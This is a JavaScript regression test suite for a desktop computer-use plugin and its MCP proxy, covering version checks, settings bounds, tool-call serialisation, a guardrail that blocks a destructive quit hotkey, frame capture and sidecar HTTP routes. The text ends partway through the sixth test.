// End-to-end regression test suite for AGY Computer Use v0.8.0 (`cua-driver >= 0.88.0`, verified on `0.88.2`).

import assert from 'node:assert/strict';
import { EventEmitter } from 'node:events';
import { mkdtempSync, readFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { PassThrough } from 'node:stream';
import test from 'node:test';
import vm from 'node:vm';

import {
  CuaError,
  CuaMcpBridge,
  buildDriverConfigCommands,
  normalizeDriverConfig,
} from '../src/cua/bridge.mjs';
import { FrameCaptureService } from '../src/cua/capture.mjs';
import { createMcpFilterProxy } from '../src/mcp/proxy.mjs';
import {
  extractCursorHintFromToolArgs,
  extractCursorStepsFromToolArgs,
} from '../src/pip/cursor-step-parser.mjs';
import { extractActivityFromToolCall } from '../src/pip/tool-activity-parser.mjs';
import {
  MIN_SUPPORTED_CUA_DRIVER_VERSION,
  compareSemver,
  isDriverVersionSupported,
  resolveCuaMcpArgs,
} from '../src/shared/binary.mjs';
import { PLUGIN_VERSION } from '../src/shared/constants.mjs';
import {
  classifyGuardrailAction,
  detectDestructiveHotkey,
} from '../src/shared/guardrail-rules.mjs';
import {
  DEFAULT_SETTINGS,
  createSettingsStore,
  sanitizeSettings,
} from '../src/shared/settings.mjs';
import {
  extractExportableSteps,
  generateActivityExport,
} from '../src/sidecar/exporter.mjs';
import { sanitizeMacroSteps } from '../src/sidecar/macros.mjs';
import { createLivePaneServer } from '../src/sidecar/server.mjs';
import {
  REPO_ROOT,
  parseHtmlScriptAssets,
  readUiFile,
} from './helpers/ui-loader.mjs';

const FAKE_JPEG_B64 = Buffer.from([
  0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10, 0x4a, 0x46, 0x49, 0x46, 0x00, 0x01, 0xff, 0xd9,
]).toString('base64');

const FAKE_PNG_B64 = Buffer.from([
  0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x00,
]).toString('base64');

function makeTempDir(prefix = 'agy-v080-') {
  return mkdtempSync(join(tmpdir(), prefix));
}

function createFakeStdioProc(onRequest) {
  const proc = new EventEmitter();
  proc.stdin = new PassThrough();
  proc.stdout = new PassThrough();
  proc.stderr = new PassThrough();
  proc.killed = false;
  proc.exitCode = null;
  proc.kill = () => {
    if (proc.killed) return;
    proc.killed = true;
    proc.exitCode = 0;
    proc.emit('exit', 0, 'SIGTERM');
  };
  let buf = '';
  proc.stdin.on('data', (chunk) => {
    buf += chunk.toString('utf8');
    let idx;
    while ((idx = buf.indexOf('\n')) !== -1) {
      const line = buf.slice(0, idx).trim();
      buf = buf.slice(idx + 1);
      if (!line) continue;
      onRequest(JSON.parse(line), proc);
    }
  });
  return proc;
}

function createMockSidecarDeps(tempDir, { onCallTool = null, windows = null, bridgeOverrides = {} } = {}) {
  const settingsStore = createSettingsStore({ filePath: join(tempDir, 'settings.json') });
  const toolCalls = [];
  const defaultWindows = windows || [
    {
      pid: 700,
      windowId: 800,
      appName: 'Notes',
      title: 'Workspace',
      bounds: { x: 100, y: 80, width: 1200, height: 800 },
      inVirtualDisplay: false,
      displayId: 1,
      isHostApp: false,
    },
  ];

  const bridge = {
    getStatus: () => ({
      binaryFound: true,
      binaryPath: '/fake/cua-driver',
      connected: true,
      serverInfo: { name: 'cua-driver', version: '0.88.2' },
    }),
    listTools: async () => [
      { name: 'click', description: 'Click', inputSchema: { type: 'object', properties: {} } },
      { name: 'hover', description: 'Hover', inputSchema: { type: 'object', properties: {} } },
      { name: 'drag', description: 'Drag', inputSchema: { type: 'object', properties: {} } },
      { name: 'press_key', description: 'Press key', inputSchema: { type: 'object', properties: {} } },
    ],
    callTool: async (name, args, opts) => {
      toolCalls.push({ name, args: structuredClone(args) });
      if (typeof onCallTool === 'function') {
        const res = await onCallTool(name, args, opts);
        if (res !== undefined) return res;
      }
      if (name === 'get_window_state') {
        const isPng = args?.screenshot_format === 'png';
        return {
          content: [
            {
              type: 'image',
              mimeType: isPng ? 'image/png' : 'image/jpeg',
              data: isPng ? FAKE_PNG_B64 : FAKE_JPEG_B64,
            },
          ],
          structuredContent: {
            screenshot_width: 1200,
            screenshot_height: 800,
            window_bounds: { x: 100, y: 80, width: 1200, height: 800 },
            capture_backend: 'sck',
            capture_timed_out: false,
            timings_ms: { ax: 12, capture: 18, encode: 6, total: 36 },
            ...(args?.region ? { screenshot_region: args.region } : {}),
          },
        };
      }
      if (name === 'get_desktop_state') {
        return {
          structuredContent: {
            display: { width: 1920, height: 1080 },
          },
        };
      }
      return { structuredContent: { ok: true, tool: name, args } };
    },
    runCli: async () => ({ stdout: '0.88.2', stderr: '', exitCode: 0 }),
    getGrantStatus: async () => ({
      ok: true,
      daemonRunning: true,
      activeGrants: [{ scope: 'existing-profile', browsers: ['chrome'], ttl_remaining_sec: 1200 }],
      launchGrants: [],
      permissionMode: 'standard',
    }),
    revokeGrant: async ({ scope = 'existing-profile', all = false } = {}) => ({
      ok: true,
      revokedAll: Boolean(all),
      scope: all ? 'all' : scope,
      activeGrants: [],
      launchGrants: [],
      permissionMode: 'standard',
    }),
    runDriverDoctorFix: async () => ({
      ok: true,
      fixed: true,
      passed: true,
      doctorOk: true,
      probes: [{ label: 'launch_services', status: 'pass', message: 'clean' }],
    }),
    setDriverConfig: async (patch) => ({
      ok: true,
      config: normalizeDriverConfig(patch),
    }),
    destroy: () => {},
    ...bridgeOverrides,
  };

  const discovery = {
    getSnapshot: async () => ({
      windows: defaultWindows.map((w) => ({ ...w })),
      displays: [],
      displaysKnown: true,
      sessions: [],
      permissions: { accessibility: true, screenRecording: true, accessibilityScope: 'all_apps' },
    }),
    listWindowsOnly: async () => ({
      windows: defaultWindows.map((w) => ({ ...w })),
      displays: [],
    }),
    invalidate: () => {},
    invalidateWindows: () => {},
  };

  return { settingsStore, bridge, discovery, toolCalls };
}

test('1. binary.mjs & settings.mjs: 0.88.0 floor, SemVer helpers, MCP launch flags, and captureTimeoutMs bounds', () => {
  assert.equal(MIN_SUPPORTED_CUA_DRIVER_VERSION, '0.88.0');
  assert.equal(compareSemver('0.88.2', '0.88.0'), 1);
  assert.equal(compareSemver('0.88.0', '0.88.0'), 0);
  assert.equal(compareSemver('0.87.9', '0.88.0'), -1);
  assert.equal(compareSemver('cua-driver v0.88.2-nightly.1', '0.88.2'), 0);
  assert.equal(compareSemver('not-a-version', '0.88.0'), null);

  assert.equal(isDriverVersionSupported('0.88.2'), true);
  assert.equal(isDriverVersionSupported('0.88.0'), true);
  assert.equal(isDriverVersionSupported('0.87.0'), false);
  assert.equal(isDriverVersionSupported('0.87.9'), false);
  assert.equal(isDriverVersionSupported(null), true);
  assert.equal(isDriverVersionSupported(null, '0.88.0', { strict: true }), false);

  // resolveCuaMcpArgs across packed vs legacy, foreground policies, and textOnly
  assert.deepEqual(resolveCuaMcpArgs('/bin/cua-driver', { mode: 'packed' }), ['mcp']);
  assert.deepEqual(resolveCuaMcpArgs('/bin/cua-driver', { mode: 'legacy' }), ['mcp', '--legacy-mcp']);
  assert.deepEqual(
    resolveCuaMcpArgs('/bin/cua-driver', { mode: 'packed', foregroundPolicy: 'background', textOnly: false }),
    ['mcp'],
  );
  assert.deepEqual(
    resolveCuaMcpArgs('/bin/cua-driver', { mode: 'packed', foregroundPolicy: 'allow-foreground', textOnly: true }),
    ['mcp', '--allow-foreground', '--text-only'],
  );
  assert.deepEqual(
    resolveCuaMcpArgs('/bin/cua-driver', { mode: 'legacy', foregroundPolicy: 'foreground', textOnly: true }),
    ['mcp', '--legacy-mcp', '--foreground', '--text-only'],
  );

  // sanitizeSettings bounds for mcpForegroundPolicy, mcpTextOnly, captureTimeoutMs
  const sAllow = sanitizeSettings({
    mcpForegroundPolicy: 'allow-foreground',
    mcpTextOnly: true,
    captureTimeoutMs: 12500,
  });
  assert.equal(sAllow.mcpForegroundPolicy, 'allow-foreground');
  assert.equal(sAllow.mcpTextOnly, true);
  assert.equal(sAllow.captureTimeoutMs, 12500);

  const sFg = sanitizeSettings({ mcpForegroundPolicy: 'foreground', captureTimeoutMs: 100 });
  assert.equal(sFg.mcpForegroundPolicy, 'foreground');
  assert.equal(sFg.captureTimeoutMs, 500, 'captureTimeoutMs below 500 must clamp to 500');

  const sHigh = sanitizeSettings({ mcpForegroundPolicy: 'invalid-policy', captureTimeoutMs: 999999 });
  assert.equal(sHigh.mcpForegroundPolicy, 'background', 'invalid foreground policy falls back to background');
  assert.equal(sHigh.captureTimeoutMs, 30000, 'captureTimeoutMs above 30000 must clamp to 30000');

  // Booleans, blank strings, and NaN are rejected without coercing to 500
  const base = sanitizeSettings({ captureTimeoutMs: 7500, mcpTextOnly: true });
  assert.equal(sanitizeSettings({ captureTimeoutMs: true }, base).captureTimeoutMs, 7500);
  assert.equal(sanitizeSettings({ captureTimeoutMs: false }, base).captureTimeoutMs, 7500);
  assert.equal(sanitizeSettings({ captureTimeoutMs: '   ' }, base).captureTimeoutMs, 7500);
  assert.equal(
    sanitizeSettings({ captureTimeoutMs: Number.NaN }, base).captureTimeoutMs,
    DEFAULT_SETTINGS.captureTimeoutMs,
  );
  assert.equal(sanitizeSettings({ mcpTextOnly: 'yes' }, base).mcpTextOnly, true);
  assert.equal(DEFAULT_SETTINGS.mcpForegroundPolicy, 'background');
  assert.equal(DEFAULT_SETTINGS.mcpTextOnly, false);
  assert.equal(DEFAULT_SETTINGS.captureTimeoutMs, 5000);
});

test('2. createMcpFilterProxy: 0.88+ upstream flags, hot-restart on policy change, and offline fail-closed press_key guardrail', async () => {
  const tempDir = makeTempDir('agy-v080-proxy-');
  const settingsStore = createSettingsStore({ filePath: join(tempDir, 'settings.json') });
  settingsStore.update({
    toolProfile: 'packed+browser',
    mcpForegroundPolicy: 'allow-foreground',
    mcpTextOnly: true,
    guardrailsEnabled: true,
  });

  const spawnedArgs = [];
  const upstreamToolCalls = [];
  const clientIn = new PassThrough();
  const clientOut = new PassThrough();
  const clientErr = new PassThrough();

  const proxy = createMcpFilterProxy({
    settingsStore,
    env: {},
    binaryPath: '/fake/cua-driver',
    runtimeFilePath: join(tempDir, 'nonexistent-runtime.json'),
    settingsPollIntervalMs: 25,
    inStream: clientIn,
    outStream: clientOut,
    errStream: clientErr,
    spawnFn: (_bin, args) => {
      spawnedArgs.push([...args]);
      return createFakeStdioProc((msg, proc) => {
        if (msg.method === 'initialize') {
          proc.stdout.write(
            `${JSON.stringify({
              jsonrpc: '2.0',
              id: msg.id,
              result: {
                protocolVersion: '2025-06-18',
                serverInfo: { name: 'cua-driver', version: '0.88.2' },
                capabilities: { tools: {} },
              },
            })}\n`,
          );
        } else if (msg.method === 'tools/list') {
          const isLegacy = args.includes('--legacy-mcp');
          const tools = isLegacy
            ? [
                { name: 'click', description: 'Click', inputSchema: { type: 'object', properties: {} } },
                { name: 'press_key', description: 'Press key', inputSchema: { type: 'object', properties: {} } },
                { name: 'browser_cdp', description: 'CDP', inputSchema: { type: 'object', properties: {} } },
              ]
            : [
                { name: 'apps', description: 'Apps', inputSchema: { type: 'object', properties: {} } },
                { name: 'computer', description: 'Computer', inputSchema: { type: 'object', properties: {} } },
                { name: 'browser', description: 'Browser', inputSchema: { type: 'object', properties: {} } },
              ];
          proc.stdout.write(`${JSON.stringify({ jsonrpc: '2.0', id: msg.id, result: { tools } })}\n`);
        } else if (msg.method === 'tools/call') {
          upstreamToolCalls.push(msg.params);
          proc.stdout.write(
            `${JSON.stringify({
              jsonrpc: '2.0',
              id: msg.id,
              result: { content: [{ type: 'text', text: '{"ok":true}' }] },
            })}\n`,
          );
        }
      });
    },
  });

  const waiters = new Map();
  let toolsChangedResolver = null;
  let outBuf = '';
  clientOut.on('data', (chunk) => {
    outBuf += chunk.toString('utf8');
    let idx;
    while ((idx = outBuf.indexOf('\n')) !== -1) {
      const line = outBuf.slice(0, idx).trim();
      outBuf = outBuf.slice(idx + 1);
      if (!line) continue;
      const msg = JSON.parse(line);
      if (msg.method === 'notifications/tools/list_changed' && toolsChangedResolver) {
        const fn = toolsChangedResolver;
        toolsChangedResolver = null;
        fn(msg);
      } else if (msg.id !== undefined && waiters.has(msg.id)) {
        const fn = waiters.get(msg.id);
        waiters.delete(msg.id);
        fn(msg);
      }
    }
  });

  let reqId = 1;
  const send = (method, params = {}) =>
    new Promise((resolve) => {
      const id = reqId++;
      waiters.set(id, resolve);
      clientIn.write(`${JSON.stringify({ jsonrpc: '2.0', id, method, params })}\n`);
    });

  try {
    const initRes = await send('initialize', { protocolVersion: '2025-06-18', capabilities: {} });
    assert.equal(initRes.result.serverInfo.version, PLUGIN_VERSION);
    assert.deepEqual(spawnedArgs[0], ['mcp', '--allow-foreground', '--text-only']);

    const listPacked = await send('tools/list', {});
    assert.deepEqual(
      listPacked.result.tools.map((t) => t.name),
      ['apps', 'computer', 'browser', 'annotate_screen', 'wait_for_user_step'],
    );

    // Hot-update settings to desktop + foreground + textOnly=false and await notifications/tools/list_changed
    const listChangedPromise = new Promise((resolve, reject) => {
      const timer = setTimeout(() => reject(new Error('Timed out waiting for tools/list_changed')), 1_500);
      toolsChangedResolver = (msg) => {
        clearTimeout(timer);
        resolve(msg);
      };
    });
    settingsStore.update({
      toolProfile: 'desktop',
      mcpForegroundPolicy: 'foreground',
      mcpTextOnly: false,
    });
    await listChangedPromise;

    const listLegacy = await send('tools/list', {});
    assert.deepEqual(spawnedArgs[1], ['mcp', '--legacy-mcp', '--foreground']);
    assert.deepEqual(
      listLegacy.result.tools.map((t) => t.name),
      ['click', 'press_key', 'annotate_screen', 'wait_for_user_step'],
      'desktop profile strips browser_cdp while exposing canonical 0.88+ desktop tools',
    );

    // Destructive press_key chord must fail-closed offline before reaching upstream
    const blockedRes = await send('tools/call', {
      name: 'press_key',
      arguments: { key: 'q', modifiers: ['cmd'], pid: 100, window_id: 200 },
    });
    assert.equal(blockedRes.result?.isError, true);
    assert.equal(blockedRes.result?.structuredContent?.code, 'GUARDRAIL_SIDECAR_UNAVAILABLE');
    assert.equal(upstreamToolCalls.length, 0, 'blocked call must never be forwarded upstream');
  } finally {
    proxy.close();
    rmSync(tempDir, { recursive: true, force: true });
  }
});

test('3. CuaMcpBridge: overlapping callTool requests serialize strictly FIFO (no 0.88.2 in-flight collision)', async () => {
  let inFlight = 0;
  let maxInFlight = 0;
  const receivedOrder = [];
  const delays = { step_1: 25, step_2: 10, step_3: 5 };

  const bridge = new CuaMcpBridge({
    binaryPath: '/fake/cua-driver',
    spawnFn: () =>
      createFakeStdioProc((msg, proc) => {
        if (msg.method === 'initialize') {
          proc.stdout.write(
            `${JSON.stringify({
              jsonrpc: '2.0',
              id: msg.id,
              result: { serverInfo: { name: 'cua-driver', version: '0.88.2' } },
            })}\n`,
          );
          return;
        }
        if (msg.method === 'tools/call') {
          inFlight += 1;
          maxInFlight = Math.max(maxInFlight, inFlight);
          receivedOrder.push(msg.params.name);

          if (inFlight > 1) {
            inFlight -= 1;
            proc.stdout.write(
              `${JSON.stringify({
                jsonrpc: '2.0',
                id: msg.id,
                error: { code: -32000, message: 'A call is in progress' },
              })}\n`,
            );
            return;
          }

          const delay = delays[msg.params.name] ?? 5;
          setTimeout(() => {
            inFlight -= 1;
            proc.stdout.write(
              `${JSON.stringify({
                jsonrpc: '2.0',
                id: msg.id,
                result: { structuredContent: { ok: true, name: msg.params.name, seq: msg.params.arguments.seq } },
              })}\n`,
            );
          }, delay);
        }
      }),
  });

  try {
    const [r1, r2, r3] = await Promise.all([
      bridge.callTool('step_1', { seq: 1 }),
      bridge.callTool('step_2', { seq: 2 }),
      bridge.callTool('step_3', { seq: 3 }),
    ]);

    assert.equal(maxInFlight, 1, 'CuaMcpBridge must never overlap tools/call RPCs on 0.88.2');
    assert.deepEqual(receivedOrder, ['step_1', 'step_2', 'step_3']);
    assert.equal(r1.structuredContent.seq, 1);
    assert.equal(r2.structuredContent.seq, 2);
    assert.equal(r3.structuredContent.seq, 3);
  } finally {
    bridge.destroy();
  }
});

test('4. CuaMcpBridge: Driver Runtime Config (8 keys + reset + unknown fail-closed), Grants, Doctor --fix, & getDriverStatus()', async () => {
  // All 8 config keys + reset + unknown key fail-closed
  const fullCommands = buildDriverConfigCommands({
    agentCursorEnabled: false,
    cursorBadges: 'verbose',
    imageFormat: 'jpeg',
    imageQuality: 80,
    maxImageDimension: 1920,
    windowState: { maxElements: 400, maxDepth: 15, timeoutMs: 2500 },
  });
  assert.deepEqual(fullCommands, [
    ['config', 'set', 'agent_cursor.enabled', 'false'],
    ['config', 'set', 'cursor.badges', 'verbose'],
    ['config', 'set', 'image.format', 'jpeg'],
    ['config', 'set', 'image.quality', '80'],
    ['config', 'set', 'max_image_dimension', '1920'],
    ['config', 'set', 'get_window_state.max_elements', '400'],
    ['config', 'set', 'get_window_state.max_depth', '15'],
    ['config', 'set', 'get_window_state.timeout_ms', '2500'],
  ]);
  assert.deepEqual(buildDriverConfigCommands({ reset: true }), [['config', 'reset']]);
  assert.throws(
    () => buildDriverConfigCommands({ unknownKey: true }),
    (err) => err instanceof CuaError && err.code === 'INVALID_ARGUMENT',
  );
  assert.throws(
    () => buildDriverConfigCommands({ image: { bogus: 123 } }),
    (err) => err instanceof CuaError && err.code === 'INVALID_ARGUMENT',
  );

  const normCfg = normalizeDriverConfig({
    agent_cursor: { enabled: false },
    cursor: { badges: 'off' },
    image: { format: 'jpeg', quality: 72 },
    max_image_dimension: 1600,
    get_window_state: {
      max_elements: 350,
      max_depth: 18,
      timeout_ms: 2000,
      saved: { max_elements: 350, max_depth: 18, timeout_ms: 2000 },
    },
  });
  assert.equal(normCfg.agentCursorEnabled, false);
  assert.equal(normCfg.cursorBadges, 'off');
  assert.equal(normCfg.imageFormat, 'jpeg');
  assert.equal(normCfg.imageQuality, 72);
  assert.equal(normCfg.maxImageDimension, 1600);
  assert.deepEqual(normCfg.windowState, {
    maxDepth: 18,
    maxElements: 350,
    timeoutMs: 2000,
    saved: { maxDepth: 18, maxElements: 350, timeoutMs: 2000 },
  });

  // Exercise CLI-backed methods on CuaMcpBridge
  const cliCalls = [];
  let failConfigShow = false;
  let driverVersion = '0.88.2';
  let activeGrants = [{ scope: 'existing-profile', browsers: ['chrome'], ttl_remaining_sec: 1500 }];

  const bridge = new CuaMcpBridge({
    binaryPath: '/fake/cua-driver',
    execFileFn: async (_bin, args) => {
      cliCalls.push([...args]);
      const key = args.join(' ');
      if (key === 'config show') {
        if (failConfigShow) throw new Error('daemon busy');
        return {
          stdout: JSON.stringify({
            agent_cursor: { enabled: true },
            cursor: { badges: 'minimal' },
            image: { format: 'png', quality: 85 },
            max_image_dimension: 1366,
            get_window_state: { max_elements: 250, max_depth: 25, timeout_ms: 1000 },
          }),
          stderr: '',
        };
      }
      if (args[0] === 'config' && (args[1] === 'set' || args[1] === 'reset')) {
        return { stdout: 'ok', stderr: '' };
      }
      if (key === 'grant status --json') {
        return {
          stdout: JSON.stringify({
            active_grants: activeGrants,
            launch_grants: [],
            permission_mode: 'standard',
          }),
          stderr: '',
        };
      }
      if (args[0] === 'revoke' && args[1] === '--grant') {
        activeGrants = [];
        return { stdout: 'revoked grant', stderr: '' };
      }
      if (key === 'revoke --all') {
        activeGrants = [];
        return { stdout: 'revoked all', stderr: '' };
      }
      if (key === 'doctor --fix --json') {
        return {
          stdout: JSON.stringify({
            ok: true,
            build: { version: driverVersion },
            probes: [{ label: 'launch_services', status: 'pass', message: 'Removed 1 duplicate copy' }],
          }),
          stderr: '',
        };
      }
      if (key === 'doctor --json') {
        return {
          stdout: JSON.stringify({
            ok: true,
            build: { version: driverVersion },
            probes: [
              { label: 'accessibility', status: 'pass', message: 'granted' },
              { label: 'launch_services', status: 'warn', message: '2 copies registered' },
            ],
          }),
          stderr: '',
        };
      }
      if (key === 'status') {
        return {
          stdout: [
            'Cua Driver daemon is running',
            '  pid: 48009',
            '  capture_ready: true (warmup_ms=152)',
            '  permission mode: standard (built_in_default)',
          ].join('\n'),
          stderr: '',
        };
      }
      if (key === 'permissions status --json') {
        return {
          stdout: JSON.stringify({
            accessibility: true,
            screen_recording: true,
            accessibility_scope: 'per_app',
            daemon_running: true,
          }),
          stderr: '',
        };
      }
      if (key === 'channel status --json') {
        return { stdout: JSON.stringify({ selected_channel: 'stable', current_version: driverVersion }), stderr: '' };
      }
      if (args[0] === 'check-update') {
        return { stdout: JSON.stringify({ current_version: driverVersion, update_available: false }), stderr: '' };
      }
      if (key === 'manifest') {
        return {
          stdout: JSON.stringify({
            binary_version: driverVersion,
            mcp_invocation: { args: ['mcp'] },
            subcommands: [{ name: 'mcp', args: [{ name: '--legacy-mcp' }] }],
          }),
          stderr: '',
        };
      }
      return { stdout: '{}', stderr: '' };
    },
  });

  try {
    // Transient config show failure after successful write returns { ok: true, config: null }
    failConfigShow = true;
    const setRes = await bridge.setDriverConfig({ imageFormat: 'jpeg', imageQuality: 75 });
    assert.deepEqual(setRes, { ok: true, config: null });
    failConfigShow = false;

    // Grants status + scoped revoke + revoke all
    const grantsBefore = await bridge.getGrantStatus();
    assert.equal(grantsBefore.ok, true);
    assert.equal(grantsBefore.daemonRunning, true);
    assert.equal(grantsBefore.activeGrants.length, 1);

    const revScoped = await bridge.revokeGrant({ scope: 'existing-profile' });
    assert.equal(revScoped.ok, true);
    assert.equal(revScoped.revokedAll, false);
    assert.equal(revScoped.scope, 'existing-profile');
    assert.equal(revScoped.activeGrants.length, 0);
    assert.ok(cliCalls.some((a) => a.join(' ') === 'revoke --grant existing-profile'));

    const revAll = await bridge.revokeGrant({ all: true });
    assert.equal(revAll.ok, true);
    assert.equal(revAll.revokedAll, true);
    assert.equal(revAll.scope, 'all');
    assert.ok(cliCalls.some((a) => a.join(' ') === 'revoke --all'));

    // doctor --fix
    const fixRes = await bridge.runDriverDoctorFix();
    assert.equal(fixRes.ok, true);
    assert.equal(fixRes.fixed, true);
    assert.equal(fixRes.passed, true);
    assert.equal(fixRes.probes.length, 1);
    assert.ok(cliCalls.some((a) => a.join(' ') === 'doctor --fix --json'));

    // getDriverStatus() parses doctorProbes, accessibilityScope, captureReady, captureWarmupMs, versionSupported
    const statusModern = await bridge.getDriverStatus({ force: true });
    assert.equal(statusModern.version, '0.88.2');
    assert.equal(statusModern.versionSupported, true);
    assert.equal(statusModern.accessibilityScope, 'per_app');
    assert.equal(statusModern.captureReady, true);
    assert.equal(statusModern.captureWarmupMs, 152);
    assert.equal(statusModern.doctorOk, true);
    assert.equal(statusModern.doctorProbes.length, 2);

    // Unsupported < 0.88.0 driver surfaces versionSupported === false
    driverVersion = '0.87.9';
    const statusOld = await bridge.getDriverStatus({ force: true });
    assert.equal(statusOld.version, '0.87.9');
    assert.equal(statusOld.versionSupported, false);
  } finally {
    bridge.destroy();
  }
});

test('5. FrameCaptureService & Sidecar GET /api/frame?region=: capture_timeout_ms, native region crop, timings_ms, & 400 fail-closed', async () => {
  const driverCalls = [];
  let nativeCalls = 0;
  let forceTimeoutEmpty = false;

  const mockBridge = {
    callTool: async (name, args) => {
      driverCalls.push({ name, args: structuredClone(args) });
      if (forceTimeoutEmpty) {
        return {
          content: [],
          structuredContent: {
            capture_backend: 'sck',
            capture_timed_out: true,
            timings_ms: { ax: 0, capture: 1200, encode: 0, total: 1200 },
          },
        };
      }
      return {
        content: [{ type: 'image', mimeType: 'image/png', data: FAKE_PNG_B64 }],
        structuredContent: {
          screenshot_width: 200,
          screenshot_height: 150,
          capture_backend: 'sck',
          capture_timed_out: false,
          timings_ms: { ax: 0, capture: 14, encode: 5, total: 19 },
          ...(args.region ? { screenshot_region: args.region } : {}),
        },
      };
    },
  };

  const svc = new FrameCaptureService(mockBridge, {
    timeoutMs: 5000,
    microCacheTtlMs: 250,
    nativeFrameProvider: async () => {
      nativeCalls += 1;
      return { buffer: Buffer.from(FAKE_JPEG_B64, 'base64'), width: 1200, height: 800 };
    },
  });

  // Full-window capture hits Tier-0 SCStream and populates micro-cache
  const full = await svc.capture({ pid: 700, windowId: 800, maxDimension: 1200, format: 'jpeg' });
  assert.equal(full.source, 'scstream');
  assert.equal(nativeCalls, 1);

  // Region capture MUST bypass both micro-cache AND Tier-0 SCStream, forwarding max_image_dimension, capture_timeout_ms, region
  const region = { x: 10, y: 20, width: 200, height: 150 };
  const crop1 = await svc.capture({
    pid: 700,
    windowId: 800,
    maxDimension: 1600,
    format: 'jpeg',
    captureTimeoutMs: 2200,
    region,
  });
  const crop2 = await svc.capture({
    pid: 700,
    windowId: 800,
    maxDimension: 1600,
    format: 'jpeg',
    captureTimeoutMs: 2200,
    region,
  });
  assert.equal(nativeCalls, 1, 'region capture must bypass Tier-0 SCStream');
  assert.equal(driverCalls.length, 2, 'region capture must bypass micro-cache');
  assert.equal(crop1.source, 'driver');
  assert.equal(crop2.source, 'driver');
  assert.equal(driverCalls[0].args.max_image_dimension, 1600);
  assert.equal(driverCalls[0].args.capture_timeout_ms, 2200);
  assert.deepEqual(driverCalls[0].args.region, region);

  const stats = svc.getStats();
  assert.deepEqual(stats.lastTimingsMs, { ax: 0, capture: 14, encode: 5, total: 19 });
  assert.equal(stats.lastCaptureBackend, 'sck');
  assert.equal(stats.lastCaptureTimedOut, false);

  // Timeout empty frame surfaces EMPTY_FRAME and sets lastCaptureTimedOut: true
  forceTimeoutEmpty = true;
  await assert.rejects(
    () => svc.capture({ pid: 700, windowId: 800, format: 'png', captureTimeoutMs: 1200, bypassMicroCache: true }),
    (err) => err instanceof CuaError && err.code === 'EMPTY_FRAME',
  );
  assert.equal(svc.getStats().lastCaptureTimedOut, true);

  // Live HTTP Sidecar GET /api/frame?region=...
  const tempDir = makeTempDir('agy-v080-frame-');
  const { settingsStore, bridge, discovery, toolCalls } = createMockSidecarDeps(tempDir);
  settingsStore.update({ captureTimeoutMs: 3300 });
  const srv = await createLivePaneServer({
    port: 0,
    dataDir: tempDir,
    settingsStore,
    bridge,
    discovery,
    enableHostInjector: false,
    enableAutoUpdateCheck: false,
    enableWatchdog: false,
    enablePassivePipObserver: false,
    enableConversationWatcher: false,
    enablePipManager: false,
    enableFilmstripCapture: false,
  });

  try {
    const okRes = await fetch(
      `${srv.origin}/api/frame?pid=700&window_id=800&dim=1600&format=png&region=10,20,200,150&token=${srv.viewerToken}`,
    );
    assert.equal(okRes.status, 200);
    const frameCall = toolCalls.find((c) => c.name === 'get_window_state');
    assert.ok(frameCall);
    assert.deepEqual(frameCall.args.region, { x: 10, y: 20, width: 200, height: 150 });
    assert.equal(frameCall.args.capture_timeout_ms, 3300);

    // Malformed region params fail-closed with HTTP 400 INVALID_ARGUMENT
    for (const badRegion of ['0,0,10,10', 'bad', '-5,10,100,100', '10,20,30']) {
      const badRes = await fetch(
        `${srv.origin}/api/frame?pid=700&window_id=800&region=${encodeURIComponent(badRegion)}&token=${srv.adminToken}`,
      );
      assert.equal(badRes.status, 400, `Expected 400 for region=${badRegion}`);
      const payload = await badRes.json();
      assert.equal(payload.ok, false);
      assert.equal(payload.code, 'INVALID_ARGUMENT');
    }
  } finally {
    await srv.close();
    rmSync(tempDir, { recursive: true, force: true });
  }
});

test('6. Sidecar move-to-main, Takeover 0.88+ canonical tools + drag.path retry, & Driver Routes Viewer 403', async () => {
  const tempDir = makeTempDir('agy-v080-routes-');
  let failDragOnce = true;

  const { settingsStore, bridge, discovery, toolCalls } = createMockSidecarDeps(tempDir, {
    onCallTool: async (name, args) => {
      if (name === 'drag' && Array.isArray(args?.path) && failDragOnce) {
        failDragOnce = false;
        throw new CuaError('screenshot_context_missing', 'screenshot_context_missing: stale window frame');
      }
      return undefined;
    },
  });

  const srv = await createLivePaneServer({
    port: 0,
    dataDir: tempDir,
    settingsStore,
    bridge,
    discovery,
    enableHostInjector: false,
    enableAutoUpdateCheck: false,
    enableWatchdog: false,
    enablePassivePipObserver: false,
    enableConversationWatcher: false,
    enablePipManager: false,
    enableFilmstripCapture: false,
  });

  const postJson = async (pathname, body, token = srv.adminToken) => {
    const res = await fetch(`${srv.origin}${pathname}`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'X-Sidecar-Token': token,
      },
      body: JSON.stringify(body),
    });
    return { status: res.status, body: await res.json() };
  };

  try {
    // 1) POST /api/window/move-to-main uses get_desktop_state({ metadata_only: 'display' }), never get_screen_size
    const moveRes = await postJson('/api/window/move-to-main', { pid: 700, windowId: 800, focus: false });
    assert.equal(moveRes.status, 200);
    assert.equal(moveRes.body.ok, true);
    assert.ok(
      toolCalls.some((c) => c.name === 'get_desktop_state' && c.args?.metadata_only === 'display'),
      'move-to-main must call get_desktop_state({ metadata_only: "display" })',
    );
    assert.equal(
      toolCalls.some((c) => c.name === 'get_screen_size'),
      false,
      'move-to-main must never call removed get_screen_size',
    );

    // 2) POST /api/takeover/input canonical 0.88+ mappings
    const dbl = await postJson('/api/takeover/input', { pid: 700, windowId: 800, action: 'double_click', x: 120, y: 240 });
    assert.equal(dbl.status, 200);
    const dblCall = toolCalls.at(-1);
    assert.equal(dblCall.name, 'click');
    assert.equal(dblCall.args.button, 'left');
    assert.equal(dblCall.args.count, 2);
    assert.equal(dblCall.args.delivery_mode, 'background');

    const rclk = await postJson('/api/takeover/input', { pid: 700, windowId: 800, action: 'right_click', x: 150, y: 260 });
    assert.equal(rclk.status, 200);
    const rclkCall = toolCalls.at(-1);
    assert.equal(rclkCall.name, 'click');
    assert.equal(rclkCall.args.button, 'right');
    assert.equal(rclkCall.args.count, 1);
    assert.equal(rclkCall.args.delivery_mode, 'background');

    const hov = await postJson('/api/takeover/input', { pid: 700, windowId: 800, action: 'hover', x: 300, y: 400 });
    assert.equal(hov.status, 200);
    const hovCall = toolCalls.at(-1);
    assert.equal(hovCall.name, 'hover');
    assert.equal(hovCall.args.x, 300);
    assert.equal(hovCall.args.y, 400);
